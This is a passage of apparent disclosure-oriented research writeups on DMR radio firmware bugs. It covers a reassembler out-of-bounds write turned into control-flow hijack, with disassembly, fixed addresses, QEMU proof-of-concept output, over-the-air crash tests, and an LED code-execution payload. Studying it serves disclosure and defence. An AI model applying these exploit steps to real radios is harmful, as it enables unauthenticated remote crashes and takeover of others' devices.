   ▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓│CTR!│AAAAAAAAAAAAAAAAAAAAA▶
   └───────── 402-byte buffer ─────┘  │  │  │
                                      │  │  └─ fn-ptr / RTOS TCB / SRAM vectors
                                      │  └──── counter clobbered too (self-corrupt)
                                      └─ dst marches forward (attacker bytes)

   WRITE-WHAT  = your DMR data-block payload
   WRITE-WHERE = &R[0x5A] + Σ(blocksize)  ← you choose it by how many blocks you send
```

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--how-we-exploit-it"></a>
#### How we exploit it
1. **Open a DMR data session** addressed to the target (or rely on monitor/promiscuous RX). The reassembler
   starts with `counter = 0`.
2. **Walk the destination out** of the buffer by sending data blocks; after ~402 bytes, `dst` passes `+0x1EC`
   and then `+0x1F4`. Position is `Σ(blocksize)`, so you place the write to the byte.
3. **Overwrite a code pointer** that the firmware will dereference: an HR-C6000 RX callback, an MQX/RTOS task or
   message-queue pointer, a saved return address in a nearby frame, or — most generically — the **VTOR-relocated
   vector table in SRAM**, so the *next* interrupt (e.g. the HR-C6000 "data ready" IRQ you are already feeding)
   jumps where you say.
4. **Land on your payload.** Because SRAM is executable (no W^X), the payload bytes you just wrote can *be* the
   shellcode; or chain to existing flash gadgets (ROP) if you prefer not to rely on executable SRAM.

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--what-this-soc-needs-for-success-mk22fn512--cortex-m4f"></a>
#### What this SoC needs for success (MK22FN512 / Cortex-M4F)
- **Unified von-Neumann map** — flash (XIP) and SRAM share one address space; a data write can land on a code
  pointer and redirected PC can execute SRAM. (Contrast a strict Harvard core, where executing written data is
  far harder.)
- **No W^X** — the MPU exists but the stock firmware doesn't enforce execute-never on SRAM → **shellcode in the
  reassembly buffer is runnable**.
- **No ASLR, static link** — buffer base, the target pointer, and flash gadgets are at **fixed, per-build VAs**;
  one offset table per firmware version suffices. (`counter` self-corrupts, so compute the write position from
  `Σ blocksize`, not from reading the counter back.)
- **No stack canary** (vendor toolchain default off) — overwriting a saved return address isn't gated.
- **A reachable code pointer downstream of R in SRAM** — the practical target: RTOS structures / callback
  tables / the SRAM vector table sit after the reassembler struct, within linear reach of the forward write.
- **Delivery budget** — all blocks must arrive within one reassembly session (before any inactivity reset); DMR
  data is ~1 block per burst, so reaching a few-hundred-byte offset is a short, ordinary data transmission. No
  auth, no pairing, no physical access.

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--fix"></a>
#### Fix
Clamp before both operations:
`if (counter + len > BUF_SIZE) { abort_reassembly(); return; }` prior to the `memcpy`, and bound/validate
`counter` and `blocksize` against the 402-byte buffer. Reset `counter` on session start and on error. (The same
one-line bound closes the DM-32 sibling bug#2.)

<a id="doc-framereassembler-writeups-onepager-dmr-reassembler-www-md--status--honesty"></a>
#### Status / honesty
- **Write primitive: binary-confirmed [RE]** on every listed image (decrypt → parity census → disassembly of the
  copy site), corroborated by the open-source OpenGD77 codebase.
- **Full RCE on MK22: [REASONED]** from the primitives above — not yet demonstrated on this exact silicon by us.
- The **live, repeatable crash** is demonstrated on the *sibling* class (DM-32 / CK803S, bug#2): **[SILICON]**
  hard-lock + **[QEMU]** control-flow hijack (PC + arg control). Treat MK22 RCE as high-confidence-but-untriggered
  until a bench trigger on a GD-77/DM-1801 confirms it.


---

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md"></a>
## FrameReassembler/writeups/STOCK_BUG2_WEAPONIZATION.md

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--stock-dm-32--bug-2-weaponized-received-frame-arbitrary-write--control-flow-hijack"></a>
### Stock DM-32 — bug #2 weaponized: received-frame arbitrary write → control-flow hijack

**Target:** stock DM-32 image `GD25080ETIG.BIN` (C-SKY CK803S, XIP @ 0x03000000, uC/OS-III,
flat memory, **no MMU / no stack canary / no NX**).
**Bug:** VULN-2 / bug #2 — received voice-LC/burst **arbitrary write (write-what-where)**, handler
fn `0x03024fd8`, memcpy site `0x03025072` (see `STOCK_LC_ACCUMULATION_OOB.md`).
**This document:** turns the proven write-what-where into a **proven control-flow hijack** (PC +
argument control) and a **received-frame → modem-TX-register** pivot, on the real CK803S core.
**Environment:** T-Head `qemu-system-cskyv2` (QEMU 8.2.94), real `-cpu ck803`, driven over the
gdb remote stub. **PURE EMULATION — no hardware, no RF.** Harness: `emu/lc_weaponize.py`,
output `emu/lc_weaponize_output.txt`.

> **⚠️ CORRECTION — the live-silicon pivot is NOT this slot (2026-12-02 / 2026-12-03).** This document is a
> **QEMU** proof that the write-what-where gives PC + argument control via the deferred-callback slot
> `0x3e174`. On the **real radio** that slot sits in the live µC/OS object area and is **firmware-managed /
> cleared**, so the hijacked pointer never persists — the OTA shot at `0x3e174` was **silent** (see
> `memory_notes/dm32-live-injection-findings.md`). The validated live code-exec pivots are instead the
> **µC/OS tick hook `OS_AppTimeTickHookPtr @ 0x423ec`** (dead BSS, invoked every tick — the LED-RCE path) and
> the **HW-proven TCB-StkPtr → fake-frame stack pivot** (10/10 GPRs + PC; two-stage restore, PC at StkPtr+0x40
> and +0x48, +0x34 = r13). See `../Firmware/writeups/EXPLOIT_PRIMITIVES_UCOS.md` §1.6 and
> `../Firmware/writeups/DM32_032_LIVE_TARGET_MAP.md` target #5. Read §4 below ("the strong weaponization") as
> the QEMU result it is, not the live weaponization.

---

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--1-the-primitive-recap"></a>
#### 1. The primitive (recap)

Bug #2's inner write block (the real firmware, `0x03025064`–`0x03025080`):

```
offset = *(u32*)(struct + 0x384)              ; struct = 0x0003bfd4 ; counter @ 0x0003c358
memcpy(struct + 90 + offset, rx, len)         ; len = struct[0x3b] = a received byte (0..255)
offset += len ; store @ 0x03025080            ; NO upper bound anywhere in the image
```

The uncapped offset counter sits at `0x0003c358`, **inside the march's own write path**
(`struct+90 = 0x0003c02e` ≤ `0x0003c358`). The contiguous march overwrites the counter with
received bytes, so `offset` becomes attacker-set and the next destination `struct+90+offset` is
**arbitrary**, with attacker content. (Minimally proven earlier in `emu/lc_arbwrite.py`.)

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--2-the-weapon-target--a-real-deferred-callback-slot"></a>
#### 2. The weapon target — a real deferred-callback slot

A write-what-where is cleanest when aimed at a **fixed-address code pointer** that the firmware
later dereferences (no dependence on task-stack layout). The stock image has exactly such a slot.

A dedicated event-flag RTOS task, fn **`0x03054b7c`**, waits on an OS event-flag group and, when
bit 2 is set, calls the **deferred-callback drain**, fn **`0x03032aa0`**:

```
0x03032aa0  push r4,r15
0x03032aa6  bsr  0x300c500          ; OS mutex pend  (lock 0x31e14)
0x03032aaa  lrw  r3, 0x3e174
0x03032aac  ld.w r3, (r3, 0x0)      ; r3 = *(0x0003e174)   <-- slot-A function pointer
0x03032aae  bez  r3, 0x3032abc      ; skip if null
0x03032ab2  lrw  r4, 0x3e174
0x03032ab4  ld.w r0, (r4, 0x4)      ; r0 = *(0x0003e178)   <-- slot-A argument
0x03032ab6  jsr  r3                 ; *** CALL the pointer with the argument ***
0x03032ab8  movi r3, 0
0x03032aba  st.w r3, (r4, 0x0)      ; clear slot A (one-shot)
0x03032abc  ... identical for slot B at 0x0003e16c ...
0x03032ad0  bsr  0x300c53c          ; OS mutex post
0x03032ad4  pop  r4,r15
```

So the firmware keeps a 2-entry callback queue in BSS:

| global       | meaning                    |
|--------------|----------------------------|
| `0x0003e174` | slot-A function pointer     |
| `0x0003e178` | slot-A argument (→ `r0`)     |
| `0x0003e16c` | slot-B function pointer     |
| `0x0003e170` | slot-B argument (→ `r0`)     |

The normal **producer**, fn `0x03032ae0`, fills these slots and posts the flag; the drain calls
each non-null pointer with its argument and clears it. This is ordinary background work — it runs
in normal radio operation **with no attacker interaction**. An arbitrary write that puts an
attacker pointer+argument into slot A causes the **next drain** to call attacker-chosen code with
an attacker-chosen `r0`, through the firmware's own legitimate `jsr r3`.

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--3-end-to-end-demonstration-real-core"></a>
#### 3. End-to-end demonstration (real core)

`emu/lc_weaponize.py` drives, in order, the **real** write block and then the **real** drain
(stubbing only `memcpy 0x2b338` and the two OS mutex calls — every dst/offset computation, the
drain, the `jsr`, and the called routine are real firmware single-stepped).

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--poc-2a--pure-pc--argument-control"></a>
##### PoC-2a — pure PC + argument control
Plant, via the real counter-hijack, `*0x0003e174 = 0x1337F00E`, `*0x0003e178 = 0xC0DEA123`:

```
arbitrary write (real block 0x3025064-0x3025080): planted at iter 17
*0x0003e174 = 0x1337f00e   (attacker PC)   OK
*0x0003e178 = 0xc0dea123   (attacker arg)  OK
  PC = 0x03032ab6   [jsr r3  (drain calls slot-A callback: r3=0x1337f00e r0=0xc0dea123)]
  PC = 0x1337f00e   [PC after jsr == attacker pointer]
RESULT: PC after real `jsr r3` = 0x1337f00e , r0 = 0xc0dea123
VERDICT: CONTROL-FLOW HIJACK — received-frame arbitrary write set PC=0x1337f00e and r0=0xc0dea123.
```

(17 iterations = 16 contiguous march steps that reach and overwrite the counter at `0x0003c358`,
then one redirected write landing the 8 attacker bytes at `0x0003e174`.)

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--poc-2b--drain-calls-a-real-firmware-routine--attacker-chosen-device-register-write"></a>
##### PoC-2b — drain calls a real firmware routine → attacker-chosen device-register write
Plant `*0x0003e174 = 0x0301e0c4` (a real single-argument firmware register-write routine) and
`*0x0003e178 = 3`, then let the drain run the call:

> **NOTE / correction.** `0x0301e0c4` writes `powerTable[r0]|0x80` to register `0x160009e5`. Per
> RadioFoundry's HR-C7000 hardware map that register is in the **audio-codec** block (`0x160009C0`+),
> **not** the RF transmit chain — earlier wording here called it "TX-power," which is wrong. PoC-2b
> therefore shows the hijack making the firmware write an attacker-chosen value to an attacker-chosen
> **device register**; it does not key the transmitter. See §5.

```
arbitrary write planted at iter 17:  *0x0003e174 = 0x0301e0c4 (reg-write routine) , *0x0003e178 = 0x00000003
  PC = 0x03032ab6   [jsr r3  (drain calls slot-A callback: r3=0x0301e0c4 r0=0x00000003)]
  PC = 0x0301e0c4   [entered callee]
  PC = 0x03032ab8   [callee returned into drain (callback executed)]
  wrote 0x160009e5 [MMIO: audio-codec register (DAC/ADC) — NOT the RF transmit chain]
  reg 0x160009e5 : before=0x00  after=0x8a  (bit7 SET by the received frame)
  memory-access fidelity report (5 classified accesses; 1 MMIO/unmapped/AHB):
    pc=0x0301e0e0 ST st.b   ea=0x160009e5 (MMIO: modem buffer RAM + codec registers) val=0x8a [audio-codec register (DAC/ADC) — NOT the RF transmit chain]
VERDICT: END-TO-END — received-frame arbitrary write -> firmware called attacker-chosen routine
         -> attacker-chosen device register written (codec MMIO, not RF TX).
```

A received transmission → bug #2 arbitrary write → the firmware's own background task calls an
attacker-chosen routine → the HR-C7000 device register `0x160009e5` is written (`powerTable[3] | 0x80`
= `0x8a`). This reaches the same register as the VULN-1 chain, via a completely different primitive
(fixed-address fn-pointer, not a stack-overflow epilogue). (As noted above, that register is audio-codec,
not RF TX; the point PoC-2b makes is attacker-controlled **device-register** access through the hijack.)

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--4-why-this-is-the-strong-weaponization"></a>
#### 4. Why this is the strong weaponization

- **Fixed-address target.** Slot A is a constant BSS address (`0x0003e174`), so the write is fully
  deterministic — unlike a saved-return-address target, it does not depend on the live DMR task's
  stack address.
- **Legitimate call site.** PC transfer happens at the firmware's own `jsr r3` (`0x03032ab6`),
  reached by a normal background task — no need to also corrupt a return address or defeat any
  control-flow check (there are none on this target anyway).
- **PC *and* argument control.** The drain passes `r0 = *0x0003e178`, so the attacker chooses both
  the callee and its first argument — enough to call an arbitrary firmware routine with a chosen
  argument (PoC-2b) or to pivot to a ROP stage.
- **No user interaction.** The drain is background work; the corrupted slot fires on the next drain.

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--5-honest-scope--caveats"></a>
#### 5. Honest scope / caveats

- **Emulation, not hardware; and the register is modeled as plain RAM.** The core, the write block, the
  drain, the `jsr`, and the called routine `0x0301e0c4` are real and single-stepped; `memcpy` and the two
  OS mutex calls are emulated/stubbed to avoid running the full uC/OS-III scheduler. The emulator backs the
  `0x16000000` window as ordinary memory, so PoC-2b's "register write" is verified only by reading it back
  as RAM. It proves the **firmware code path + the write under attacker control** — not the hardware effect.
  The harness now makes this explicit: a memory-access tracer (`emu/mmio_trace.py` + `emu/hrc7000_map.py`)
  classifies every access against the real HR-C7000 map and labels this write as audio-codec MMIO (see the
  `memory-access fidelity report` line above). It also relocated the scratch stacks into real IRAM — the
  previous `0x000f0000` was in the UNMAPPED SRAM→flash gap on real silicon. See `emu/HARNESS_FIDELITY.md`.
- **The register is audio-codec, not RF TX.** `0x160009e5` (and `0x160009cb` in the VULN-1 chains) are in
  the HR-C7000 codec block (`0x160009C0`+, per RadioFoundry's map). So PoC-2b demonstrates attacker-chosen
  **device-register** access via the hijack, not transmitter keying. A real RX→unsolicited-TX result would
  re-aim the hijack at the modem TX path (`LAYER2_TXRX_CTRL`/`FM_PTT` @ `0x11000000`, DAC-B PA drive,
  PA-select GPIOs `0x23`/`0x37`, FD6818) and be confirmed with an RF probe on the TX output
  (conducted/attenuated bench — see `STOCK_HW_RF_TEST_PLAN.md`).
- **OTA delivery.** The crafted embedded-LC/burst frames must carry valid FEC/CRC to be accepted
  (computable; shared with the VULN-2 trigger).
- **Drain cadence.** The drain runs when the task's event-flag bit 2 is posted, which happens on
  normal callback registration (producer `0x03032ae0`). The corrupted slot-A fires on the next
  drain. An attacker could also post the flag deterministically using the same arbitrary write
  (the flag word is itself a writable global), but that extra step was not needed for this proof.
- The march overwrites a contiguous BSS swath from `0x0003c02e` up to the counter before the
  redirected write; on hardware this transient corruption precedes the hijack (consistent with the
  "guaranteed DoS at shorter extents, RCE at full extent" characterization).

<a id="doc-framereassembler-writeups-stock-bug2-weaponization-md--6-reproduce"></a>
#### 6. Reproduce

```
emu/run_harness.sh                 # MEM=384M (maps the 0x16000000 modem window), gdbstub :1234
python3 emu/lc_weaponize.py        # drives both PoCs; prints the transcript above
```

Related: `STOCK_LC_ACCUMULATION_OOB.md` (the bug), `emu/lc_arbwrite.py` (write-what-where proof),
`STOCK_RCE_ROP.md` / `emu/rop_tx_chain.py` (VULN-1 RX→TX), `STOCK_DM32_MASTER.md` (overview),
`DM32_STOCK_SECURITY_ADVISORY.md` (coordinated-disclosure draft).


---

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md"></a>
## FrameReassembler/writeups/bug2-ota-ucos-RESULT.md

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md--bug-2-dmr-reassembler-oob-over-the-air--on-the-µcos-11-modded-image--result-2026-11-30"></a>
### bug #2 (DMR reassembler OOB) over the air — on the µC/OS 1:1 modded image — RESULT (2026-11-30)

Authorized coordinated-disclosure research on the owner's own DM-32UV. Conducted/attenuated RF only
(HackRF cabled to the radio). Companion to `bug2-stock-ota-RESULT.md` (stock radio, no oracle).

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md--what-this-adds-over-the-stock-ota-result"></a>
#### What this adds over the stock OTA result
The stock radio has **no debuglink → no memory oracle**: on stock, bug #2 was only a *correlational*
screen-crash. This run reproduces it on the **instrumented µC/OS 1:1 image**, which has the dbglink PEEK
oracle — so the reassembler's running-offset counter was **watched marching in RAM**, not just inferred
from a crash.

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md--setup-the-proven-recipe--see-fidelity_auditmd--dm32-fd6818-rf-rx-memory"></a>
#### Setup (the proven recipe — see FIDELITY_AUDIT.md / dm32-fd6818-rf-rx memory)
- Radio: the µC/OS exploit testbed (`ucos3_playground`, RFOUNDRY+HW+DBGLINK), DMR RX on **145.525 MHz**.
  Reassembly struct pinned at the stock **0x3bfd4**, counter field at **+0x384 (0x3c358)**, = **offset 810**
  from the buffer (buffer @ struct+0x5a).
- TX: HackRF **cabled to the Baofeng**, `hackrf/dmr_tx/tx_crash.py dos --target 0x0003e174 --radio hackrf`
  — the validated recipe: `devs_to_iq_c4fm` RRC, fs=2_001_600, **+1750 Hz**, 288-sym preamble, 156-sym
  TDMA gaps, confirmed 127-block rate-1/2 data packet (truncated to block 82).
- Modded-image fixes that made real OTA RX work: **per-slot LAYER2_TXRX_CTRL re-arm** in `Hrc_RxPoll`
  (reference `rx_tick`), feed deframed bursts to the cds parser (`RxShim_Inject`), and **constant
  per-packet seq** (`g_reasm_force_seq`) so real blocks accumulate instead of resetting each block.

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md--result--bug-2-oob-is-rf-reachable-with-the-counter-march-observed"></a>
#### Result — bug #2 OOB is RF-reachable, with the counter march OBSERVED
1. First frame: the reassembler counter marched **0 → 516** (43 real deframed blocks × 12 B), read live
   over the dbglink (`peek 0x3c358`). This is the bug #2 accumulation path driven by **genuine off-air
   DMR**, not host injection.
2. A following frame pushed the counter **past 810** (the counter field's own offset): the running-offset
   `memcpy(buffer+counter, block)` wrote a received block **onto the counter field → self-hijack →
   arbitrary write** on the next block.
3. The radio **HARD-LOCKED**: dbglink dead on 3 pings, no watchdog recovery (12 s) — requires a battery
   pull. Matches the stock OTA observation (reassembler OOB → unmapped write → hard-lock, battery pull).

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md--honesty--limits"></a>
#### Honesty / limits
- The self-hijack was reached by **accumulation across frames** (constant seq), because per-frame deframe
  is ~46% on the testbed (RadioFoundry gets 76%; stock, tighter coupling, ~100%). So block **81**
  specifically did not land on the counter in one packet — the counter crossed 810 by running total. Same
  OOB *primitive* (counter self-hijack → arbitrary write), reached over multiple sends.
- The write TARGET was therefore **uncontrolled** (V = whatever block data sat at offset 810) → this is the
  **DoS** variant (fault/hard-lock), not yet a controlled write-what-where. A controlled OTA write (block
  81 carrying a chosen V, as `tx_crash dos --target` intends) needs a higher single-packet deframe rate —
  the lever is the deferred **clock fix** (testbed runs on the slow loader clock; audit §A) and/or tighter
  RF coupling.
- The fault was a hard hang (no `g_crash` captured), so the exact fault PC isn't recorded; the evidence is
  the **direct counter-march oracle (0→516)** plus the crash correlating with the counter crossing 810.

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md--recovery"></a>
#### Recovery
Battery pull (bootloader 0x03000000–0x0300BFFF untouched). It reboots into the testbed; dbglink returns.
Then reflash at will with `flash_self.py` (no PTT+SK1).

<a id="doc-framereassembler-writeups-bug2-ota-ucos-result-md--next-to-get-a-controlled-ota-write-what-where-not-just-dos"></a>
#### Next (to get a CONTROLLED OTA write-what-where, not just DoS)
- Raise single-packet deframe toward ~100% (safe park-on-oscillator clock reclock from RAM; or tighter
  coupling) so block 81's chosen V lands on the counter in one packet.
- Model the confirmed rate-1/2 **10-byte** data stride + DBSN ordering so the block index maps 1:1 to the
  stock's offset march (block 81 × 10 = 810).
- Also get the data **header** to deframe to open the sequence the stock way (rx_headers=0 so far).


---

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md"></a>
## FrameReassembler/writeups/bug2-stock-ota-RESULT.md

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--bug-2-on-the-stock-dm-32-over-the-air--result-in-progress"></a>
### bug #2 on the STOCK DM-32 over the air — RESULT (in progress)

Authorized coordinated-disclosure research on the owner's own radios. Conducted / attenuated RF.
Companion to `bug2-regwrite-silicon-RESULT.md` (#5, register-write) and `cleanret-REPRO-ATTEMPT-2026-11-29.md`.

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--setup"></a>
#### Setup
- STOCK radio: flashed stock firmware (`GD25080ETIG.BIN` app), DMR ID 123, CC1 / TS1 / TG1, 145.525 MHz
  (confirmed by dsd-fme decode of its own TX). Serial `/dev/cu.usbserial-83420` answers NO debuglink
  (stock) → **there is no memory oracle on this radio.**
- TX: bladeRF (FPGA 0.16.0), CONDUCTED via a 40 dB attenuator to the stock radio's antenna port.
- Frame builder: `hackrf/dmr_tx/tx_crash.py`, PROVEN OTA recipe (confirmed-retry + 288-sym preamble +
  156-sym TDMA gaps + `devs_to_iq_c4fm` RRC + +1750 Hz). Validated decodable on a real DM-32:
  HackRF→Open25 gave `rx_packets++`, dst=123 accepted "for us".
- **Tooling-bug caveat:** before 2026-11-29, bladeRF TX used `format=sc16q11` (invalid in bladeRF-cli)
  and silently emitted NOTHING. Fixed to `format=bin`. All pre-fix "stock OTA, no effect" observations
  are confounded by non-delivery — NOT evidence the bug is inert.

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--oracle-and-its-limits"></a>
#### Oracle (and its limits)
Stock radio has no debuglink → cannot PEEK memory. Oracles available:
1. A benign APRS record appearing in the stock radio's APRS list (operator-observed) = delivery +
   reassembly + classify + store all worked.
2. Crash: operator observation of reboot/freeze. **Correlational, not a memory proof** (weaker than
   #5's register PEEK). Strengthened by a control design — benign control should NOT reboot, weaponized
   should — repeated.

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--test-1--delivery-benign-unique-source-id"></a>
#### Test 1 — delivery (benign, unique source ID)
- Frame: benign valid APRS record, dst=123 (private), **src=5551212** (unique, to tell live from stale),
  proven recipe, 3 reps via bladeRF @ gain 45, 2026-11-29.
- Expected if the conducted link delivers: a NEW APRS entry from **5551212** on the stock radio.
- OUTCOME (2026-11-29): the stock radio **LOCKED UP** — APRS screen frozen showing the previous record
  (src 1234567), no buttons responding; src=5551212 was never displayed (froze during/after processing it).
  An observed **received-frame DoS** — BUT these "benign" records are 86 bytes and overflow the 80-byte
  `addAprsRecord` buffer by 6 bytes (see finding below), so this is NOT a benign store. Recovery =
  power-cycle (stock firmware is intact in flash; no debuglink to reboot it remotely).

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--finding-2026-11-29--confirmed-a-received-86-byte-aprs-record-reproducibly-hard-locks-the-stock-radio-bug-1-rf-reachable"></a>
#### FINDING (2026-11-29) — CONFIRMED: a received ~86-byte APRS record reproducibly HARD-LOCKS the stock radio (bug #1 RF-reachable)

**CONFIRMED REPRODUCIBLE once the bladeRF cable was on TX1.** (The earlier delivery failures were the cable on RX1 — bladeRF TX goes out TX1, so nothing reached the radio; see the SUPERSEDED note below.) A received ~86-byte APRS record — sent as benign APRS records, src `9999999` then `8888888`, bladeRF @ gain 60 — is RECEIVED and STORED (the src ID appears on the stock radio's APRS screen) and THEN the radio **hard-locks**. The 2nd occurrence did NOT respond to the power button (required a **battery pull**). Reproduced TWICE. 86 bytes is 6 over the 80-byte `addAprsRecord` list buffer → **store-then-hang = the `addAprsRecord` overflow (bug #1) triggered via a RECEIVED frame.** So **bug #1 IS RF-reachable** (this supersedes the earlier "did NOT reproduce / not RF-reachable" note below, which was a NON-DELIVERY artifact). The bug #2 weaponized frame separately showed "no change." TODO to clinch attribution: a genuinely <80 B record (should store but NOT lock = proves it's the size/overflow) and a ≥116 B record (tests whether the overrun reaches saved r15 = PC control, not just DoS).

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--superseded--non-delivery-artifact-cable-was-on-rx1-earlier-a-one-off-freeze-that-did-not-reproduce"></a>
##### (SUPERSEDED — non-delivery artifact, cable was on RX1) earlier: a one-off freeze that did NOT reproduce

**REPRODUCTION FAILED.** Re-sending the SAME 86-byte record ×8 did NOT freeze the stock radio — it stayed
responsive and stored the record (one entry, src 1234567; only "course" populated = a cosmetic NMEA-parse
mismatch, not a memory issue). So the earlier freeze did NOT reproduce, and the "received oversized APRS
record → freeze (bug #1 RF-reachable)" hypothesis is **NOT supported**. A received 86-byte record is stored
without crashing — consistent with the earlier conclusion that the RECEIVE store path does NOT reach the
`addAprsRecord` 80-byte buffer (so **bug #1 likely remains NOT RF-reachable**). The first freeze is now
UNEXPLAINED / non-reproducible: a possible one-off, or a condition not yet isolated — notably the freeze
run added a 2nd DISTINCT src (5551212) to the list while 1234567 was present, whereas this run used one src
(untested whether a 2nd distinct entry matters). **DEFINITIVE test still to run:** a ≥116-byte received
record (past the saved-r15 offset). If THAT does nothing, bug #1 is confirmed not RF-reachable; if it
crashes/PC-controls, it is. Until then, no bug #1 RF-reachability claim.

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--original-observation-for-the-record"></a>
##### Original observation (for the record)

The "benign" delivery records are **86 bytes** reassembled (`tx_crash.benign_content` = head(9) + GPRMC(71),
then CRC-padded) — **6 bytes over the 80-byte `addAprsRecord` buffer** (saved r15/PC is at offset 116, not
reached). So every "delivery check" shot was actually a small overflow of a RECEIVED APRS record, not a
benign store. The stock radio stored several (1234567 appeared) then FROZE around the 5551212 run, and
**recovered on power-cycle** — consistent with cumulative 6-byte stack corruption → runtime hang/fault.

**This challenges the earlier conclusion that bug #1 is "NOT RF-reachable (compose/TX-fed)."** A received
APRS record > 80 bytes appears to reach an unclamped store (very likely `addAprsRecord`) over the air.

HONESTY / limits:
- Causation is NOT proven — the stock radio has no debuglink, so this is a correlational screen-observation
  (freeze after an 86-byte received record; recovered by power-cycle). Could be `addAprsRecord` (bug #1) via
  a received record, or a distinct receive-store overflow, or an APRS-list accumulation bug.
- **Process error (owned):** I labeled these frames "benign" without checking the record size; they were
  not benign. The 86-byte size was computable all along.

VERIFY before any claim:
1. QEMU: re-examine whether the RECEIVE → APRS-store path reaches `addAprsRecord` with the received length
   (the earlier `replay_bug1` may have modeled only the compose/TX feed).
2. Controlled hardware repro (radio recovered): a genuinely <80-byte record (control — should NOT freeze)
   vs an 86-byte record (should freeze) vs a ≥116-byte record (would test saved-r15 / PC control).

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--test-2--weaponized-crash-bug-2"></a>
#### Test 2 — weaponized crash (bug #2)
- Frame: `tx_crash.py weaponized` — 127-block confirmed data packet; block 81 injects the offset counter
  V=8508; block 82 writes {ptr=0x1337F00E (unmapped), arg=0xC0DEA123} into the deferred-callback slot
  0x3e174; the drain task's `jsr r3` then fetches from 0x1337F00E → prefetch abort. Offline-verified:
  all 127 CRC-9s valid; V and ptr land correctly (STRUCT+90+V+10 == 0x3e174).
- Plan: control design — alternate benign (control) and weaponized shots; record which reboot.
- OUTCOME (2026-11-29, delivery confirmed): the weaponized frame DELIVERED (operator saw the RX signal indicator move for all 5 frames) but the radio did NOT crash/lock — it stayed fine. So bug #2's OTA weaponized write is **SILENT on real stock** (no observable crash), matching the QEMU prediction that the OOB march corrupts DMR globals then the reassembler bails gracefully at its CC check. Contrast bug #1 (86 B APRS record) which reproducibly HARD-LOCKS the radio. DoS "sweep" (block82 → direct unmapped-address writes): **CONFIRMED (2026-11-29)** — the sweep's first target (`0xFFFFFFF0`, per the SWEEP_TARGETS order; operator saw it lock IMMEDIATELY) hard-locked the radio: signal bar frozen solid white, clock stopped, power button dead (required a battery pull). So bug #2's reassembler OOB write IS an RF-reachable DoS when aimed at an unmapped address (direct data-abort), even though the callback-slot weaponization was silent. **BOTH bugs are now confirmed as RF-reachable hard-lock DoS on the stock radio over the air: bug #1 (oversized ~86 B APRS record → `addAprsRecord` overflow) and bug #2 (reassembler OOB → unmapped write).** (Open: whether either reaches PC control vs DoS-only — the ≥116 B / controlled tests remain.)

<a id="doc-framereassembler-writeups-bug2-stock-ota-result-md--status"></a>
#### Status
Delivery test fired (src=5551212), awaiting operator confirmation. **No stock-silicon crash / PC-control
verdict is asserted** until Test 2 produces an observed, repeated result. Addresses (STRUCT 0x3bfd4, slot
0x3e174) are from the stock dump that is flashed and were validated in the QEMU gate-replay
(`emu/replay_bug2.py`), but OTA reach and the MPU fault behaviour on real silicon remain to be shown here.


---

<a id="doc-ledblinkpayload-readme-md"></a>
## LEDblinkPayload/README.md

<a id="doc-ledblinkpayload-readme-md--ledblinkpayload--visible-code-execution-proof-on-the-dm-32uv-stock-radio"></a>
### LEDblinkPayload — visible code-execution proof on the DM-32UV stock radio

The **LED blink** is the human-visible proof that attacker-delivered code runs on a stock Baofeng
DM-32UV. A tiny C-SKY stub is placed in radio RAM and the µC/OS tick hook is pointed at it, so the
firmware calls our code **every scheduler tick** and it drives the front-panel LED. Alternating
red/green that nothing in the normal UI produces = our code executing on the CPU.

This is the payload + delivery half of the **bug #2 (DMR reassembler write-what-where)** finding. The
write primitive itself, the RF framing, and the OTA recipe live in the sibling
`~/Downloads/FrameReassembler/` folder; the hardware/platform facts live in `~/Downloads/Firmware/`.

Target: DM-32UV (DP570UV), C-SKY CK803S, Micrium µC/OS-III, XIP @ 0x03000000, firmware v1.01.032.
**Authorized research on the owner's own radios.** All RF is conducted/attenuated (SDR → 80 dB pad →
radio). Two bench radios: **A** = debuglink (DMR ID 123, bladeRF), **B** = clean stock (DMR ID 1,
HackRF). See the `dm32-bench-radios` skill.

---

<a id="doc-ledblinkpayload-readme-md---validated-what-is-proven"></a>
#### ✅ Validated (what is proven)
- **Code executes from RF-written RAM.** `OS_AppTimeTickHookPtr @ 0x000423ec` is read by
  `OSTimeTickHook` every tick and, when non-zero, called (`if(*0x423ec) jsr`). It is `0`/unused on stock,
  so setting it installs a per-tick hook. Pointing it at our stub @ `0x43000` runs the stub every tick.
- **Visible LED-on RCE.** The stub writes GPIO bank-B data register `DR = 0x14100000`: red = bit0,
  green = bit1 (**PTT = bit11 — never touched by the LED stubs**). Readback at `EXT_PORTA = 0x14100050`.
  `ledtick` drives `DR 0x04→0x07` (solid red+green); `ledmix` alternates red-only / green-only ~1 s each.
- **Fully OTA on clean stock (Radio B).** Both the stub *and* the hook pointer are delivered by the bug
  over RF (no debuglink used for the attack). The LED is the only oracle. See
  `drivers/bladerf/clean_stock_led_rce.py`.
